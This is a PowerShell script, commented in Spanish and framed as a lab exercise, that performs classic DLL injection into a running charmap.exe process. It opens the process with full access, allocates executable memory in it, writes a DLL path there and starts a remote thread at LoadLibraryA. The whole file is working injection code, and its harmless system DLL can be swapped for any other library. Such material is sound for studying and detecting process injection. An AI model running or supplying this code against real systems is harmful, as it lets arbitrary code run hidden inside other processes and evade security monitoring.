# Invoke-DLL-Inject.ps1
# Versión final del laboratorio de inyección de DLL en un proceso objetivo.
# Este script fuerza a un proceso existente a cargar una librería (.dll) en su memoria.
Write-Host "Arquitectura de PowerShell (Bytes por Puntero): $([System.IntPtr]::Size)"
# --- Configuración ---

# El proceso objetivo. Usamos 'charmap.exe' porque es un proceso simple y predecible.
$procesoObjetivo = "charmap.exe"
# La DLL que vamos a inyectar. Usamos una DLL de sistema inofensiva.
$rutaDll = "C:\Windows\System32\winbio.dll"


# --- Lógica Principal ---

# 1. Obtenemos el proceso objetivo.
Write-Host "[*] Buscando el proceso objetivo: $procesoObjetivo..."
$proceso = Get-Process -Name $procesoObjetivo -ErrorAction SilentlyContinue
if (-not $proceso) {
    # Si no se encuentra el proceso, se muestra un error claro y el script termina.
    Write-Host "[!] Proceso '$procesoObjetivo' no encontrado. Por favor, asegúrate de que el programa está abierto." -ForegroundColor Red
    exit
}
$idProceso = $proceso.Id
Write-Host "[+] Objetivo encontrado con éxito. PID: $idProceso"

# 2. Definición de las funciones de la API de Windows que necesitaremos.
# Esto permite a PowerShell usar funciones de bajo nivel del sistema operativo.
Add-Type -TypeDefinition @"
using System;
using System.Text;
using System.Runtime.InteropServices;
public class Win32 {
    // Abre un proceso existente para poder interactuar con él.
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);
    
    // Obtiene un "handle" o puntero a un módulo ya cargado (como kernel32.dll).
    [DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string lpModuleName);
    
    // Encuentra la dirección de memoria de una función dentro de un módulo (como LoadLibraryA).
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
    
    // Asigna memoria virtual dentro de otro proceso.
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, int dwSize, uint flAllocationType, uint flProtect);
    
    // Escribe datos en la memoria de otro proceso.
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesWritten);
    
    // Crea un nuevo hilo de ejecución en otro proceso, que comenzará en la dirección que le indiquemos.
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
}
"@

# 3. Lógica de Inyección de DLL

# Obtenemos un handle al proceso objetivo con todos los permisos necesarios.
$handleProceso = [Win32]::OpenProcess(0x1F0FFF, $false, $idProceso)
if ($handleProceso -eq [IntPtr]::Zero) { Write-Host "[!] Fallo al obtener handle del proceso."; exit }

# Convertimos la ruta de nuestra DLL a un array de bytes para poder escribirla en la memoria.
$bytesRutaDll = [System.Text.Encoding]::ASCII.GetBytes($rutaDll + "`0")

# Asignamos memoria dentro de 'charmap.exe' para guardar la ruta de nuestra DLL.
$direccionBase = [Win32]::VirtualAllocEx($handleProceso, [IntPtr]::Zero, $bytesRutaDll.Length, 0x3000, 0x40)
if ($direccionBase -eq [IntPtr]::Zero) { Write-Host "[!] Fallo al asignar memoria."; exit }

# Escribimos la ruta "C:\Windows\System32\winbio.dll" en la memoria que acabamos de asignar.
$bytesEscritos = 0
[Win32]::WriteProcessMemory($handleProceso, $direccionBase, $bytesRutaDll, $bytesRutaDll.Length, [ref]$bytesEscritos) | Out-Null
Write-Host "[+] Ruta de la DLL escrita en la memoria de $procesoObjetivo."

# Para forzar a 'charmap.exe' a cargar nuestra DLL, llamaremos a la función 'LoadLibraryA'.
# Esta función existe en 'kernel32.dll' y está presente en casi todos los procesos.
$handleKernel32 = [Win32]::GetModuleHandle("kernel32.dll")
$direccionLoadLibrary = [Win32]::GetProcAddress($handleKernel32, "LoadLibraryA")
if ($direccionLoadLibrary -eq [IntPtr]::Zero) { Write-Host "[!] Fallo al obtener la dirección de LoadLibraryA."; exit }
Write-Host "[+] Dirección de LoadLibraryA encontrada."

# Finalmente, creamos un hilo remoto en 'charmap.exe'.
# El hilo comenzará a ejecutarse en la dirección de 'LoadLibraryA'.
# Como argumento, le pasamos la dirección donde escribimos la ruta de nuestra DLL.
$handleHilo = [Win32]::CreateRemoteThread($handleProceso, [IntPtr]::Zero, 0, $direccionLoadLibrary, $direccionBase, 0, [IntPtr]::Zero)
if ($handleHilo -eq [IntPtr]::Zero) { Write-Host "[!] Fallo al crear el hilo remoto."; exit }

Write-Host "[+] ¡ÉXITO! Inyección de DLL completada." -ForegroundColor Green